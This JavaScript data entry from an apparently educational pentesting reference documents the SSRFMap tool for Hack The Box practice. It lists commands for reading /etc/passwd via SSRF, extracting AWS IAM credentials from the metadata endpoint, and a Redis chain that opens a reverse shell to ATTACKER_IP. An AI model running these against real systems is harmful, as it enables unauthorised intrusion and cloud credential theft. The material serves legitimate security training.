// NullPath Tool — SSRFMap (Expanded)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'ssrfmap', name: 'SSRFMap', category: ToolCategory.WEB_EXPLOIT, tier: ToolTier.TIER_2,
  platforms: ['Linux'], website: 'https://github.com/swisskyrepo/SSRFmap', github: 'https://github.com/swisskyrepo/SSRFmap',
  attackPhases: [AttackPhase.FOOTHOLD],
  whatItIs: {
    oneLiner: 'Automated SSRF exploitation framework with module-based attack chains.',
    longDescription: 'SSRFMap automates the exploitation of Server-Side Request Forgery vulnerabilities. Once you find an SSRF, SSRFMap provides modules to escalate the impact — read internal files, access cloud metadata endpoints (AWS/GCP), scan internal networks, and even achieve RCE through SSRF-to-Redis/Memcached chains.',
    keyCapabilities: [
      'AWS/GCP/Azure metadata extraction', 'Internal port scanning via SSRF', 'File reading through SSRF',
      'Redis exploitation via SSRF', 'Memcached exploitation', 'Custom module system',
      'Automatic URL scheme testing (file://, gopher://, dict://)',
    ],
  },
  installation: { methods: [{ platform: 'Git', command: 'git clone https://github.com/swisskyrepo/SSRFmap && cd SSRFmap && pip3 install -r requirements.txt', notes: '' }], verifyCommand: 'python3 ssrfmap.py -h', requiredPrivileges: 'None' },
  coreConcepts: [
    { name: 'Key Flags', items: [
      { flag: '-r', name: 'Request', description: 'Request file (from Burp) with SSRF injection point marked as XXXX.com', difficulty: Difficulty.BEGINNER },
      { flag: '-p', name: 'Parameter', description: 'Vulnerable parameter name', difficulty: Difficulty.BEGINNER },
      { flag: '-m', name: 'Module', description: 'Attack module to use', difficulty: Difficulty.BEGINNER },
      { flag: '--lhost', name: 'Local Host', description: 'Your attacker IP for reverse connections', difficulty: Difficulty.INTERMEDIATE },
      { flag: '--lport', name: 'Local Port', description: 'Your attacker port', difficulty: Difficulty.INTERMEDIATE },
    ]},
    { name: 'Modules', items: [
      { flag: 'readfiles', name: 'Read Files', description: 'Read internal files via file:// protocol', difficulty: Difficulty.BEGINNER },
      { flag: 'portscan', name: 'Port Scan', description: 'Scan internal network through SSRF', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'networkscan', name: 'Network Scan', description: 'Discover internal hosts via SSRF', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'axfr', name: 'AWS Metadata', description: 'Extract AWS EC2 metadata (169.254.169.254)', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'redis', name: 'Redis', description: 'Exploit internal Redis via gopher://', difficulty: Difficulty.ADVANCED },
    ]},
  ],
  beginnerUsage: [
    { title: 'Read Internal Files', command: 'python3 ssrfmap.py -r request.txt -p url -m readfiles', explanation: 'Read /etc/passwd, config files through SSRF using file:// protocol.', output: 'Reading: file:///etc/passwd\nroot:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin', nextStep: 'Read application config files for database credentials.' },
    { title: 'AWS Metadata Extraction', command: 'python3 ssrfmap.py -r request.txt -p url -m axfr', explanation: 'Extract AWS EC2 instance metadata including IAM role credentials.', tips: ['AWS metadata endpoint: http://169.254.169.254/latest/meta-data/', 'IAM credentials endpoint: http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME'] },
  ],
  intermediateUsage: [
    { title: 'Internal Port Scan', command: 'python3 ssrfmap.py -r request.txt -p url -m portscan', explanation: 'Scan internal network through SSRF to discover hidden services.' },
    { title: 'Redis → RCE Chain', command: 'python3 ssrfmap.py -r request.txt -p url -m redis --lhost ATTACKER_IP --lport 4444', explanation: 'Exploit internal Redis through SSRF using gopher:// protocol to write a reverse shell.', caveats: ['Requires gopher:// protocol support in the SSRF', 'Redis must be unauthenticated'] },
  ],
  htbRecipes: [
    { name: 'SSRF → Cloud Metadata → Credentials', frequency: HTBFrequency.OCCASIONAL, difficulty: Difficulty.INTERMEDIATE, commands: [
      { step: 1, command: 'Test SSRF manually: url=http://127.0.0.1', description: 'Verify SSRF exists' },
      { step: 2, command: 'curl "http://target.htb/fetch?url=http://169.254.169.254/latest/meta-data/"', description: 'Try AWS metadata' },
      { step: 3, command: 'python3 ssrfmap.py -r request.txt -p url -m axfr', description: 'Extract full cloud credentials' },
    ], seenIn: ['HTB Cloud-themed boxes'] },
  ],
  commonMistakes: [
    { mistake: 'Not testing all URL schemes', why: 'SSRF may block http:// but allow file://, gopher://, dict://.', fix: 'Try: file:///etc/passwd, gopher://127.0.0.1:6379, dict://127.0.0.1:6379' },
    { mistake: 'Only testing localhost (127.0.0.1)', why: 'Internal network hosts may have more attack surface.', fix: 'Scan common internal ranges: 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16' },
  ],
  seeAlso: { tools: ['burpsuite', 'curl', 'nuclei'], technologies: [], externalLinks: [{ name: 'SSRF Bible', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html' }] },
};
